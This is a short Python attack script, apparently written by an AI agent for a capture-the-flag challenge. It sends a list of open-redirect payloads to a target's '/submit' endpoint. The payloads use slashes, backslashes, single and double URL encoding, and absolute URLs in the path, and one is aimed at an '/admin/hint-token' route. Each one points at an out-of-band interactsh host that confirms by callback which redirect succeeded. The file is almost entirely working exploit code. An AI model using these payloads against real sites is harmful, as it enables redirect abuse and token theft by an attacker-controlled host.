#!/usr/bin/env python3
from urllib.parse import quote, urlencode
from urllib.request import Request, urlopen
from urllib.error import HTTPError
import time

BASE = "http://e2fa2d5b91cb42dcb097903c4734e2e10.chal2.teagod.tech:8002"
OOB = "d9456f7e8ipq7iap8k4grmarautbx4np6.oast.site"
RAW_BACKSLASH_RETURN = "/\\\\" + OOB + "/rawbackslash"
PAYLOADS = [
    f"/login?ReturnUrl={quote('//' + OOB + '/raw', safe='')}",
    f"/login?ReturnUrl={quote('/%2f%2f' + OOB + '/encslash', safe='')}",
    f"/login?ReturnUrl={quote('/%5c%5c' + OOB + '/encbackslash', safe='')}",
    f"/login?ReturnUrl={quote(RAW_BACKSLASH_RETURN, safe='')}",
    f"/login?ReturnUrl={quote('/%252f%252f' + OOB + '/doubleenc', safe='')}",
    f"/%2f%2f{OOB}/direct-encslash",
    f"/%5c%5c{OOB}/direct-encbackslash",
    f"/\\\\\\\\{OOB}/direct-rawbackslash",
    f"/http://{OOB}/direct-absinpath",
    f"/admin/hint-token?ReturnUrl={quote('//' + OOB + '/authredir', safe='')}",
]


def post_submit(payload):
    req = Request(BASE + "/submit", data=payload.encode(), headers={"User-Agent": "codex-oob-probe/1.0"}, method="POST")
    try:
        with urlopen(req, timeout=8) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    for p in PAYLOADS:
        status, body = post_submit(p)
        print(f"{status} queued={p!r} body={body!r}")
        time.sleep(0.2)
    print("queued all; wait for interactsh callbacks")


if __name__ == "__main__":
    main()
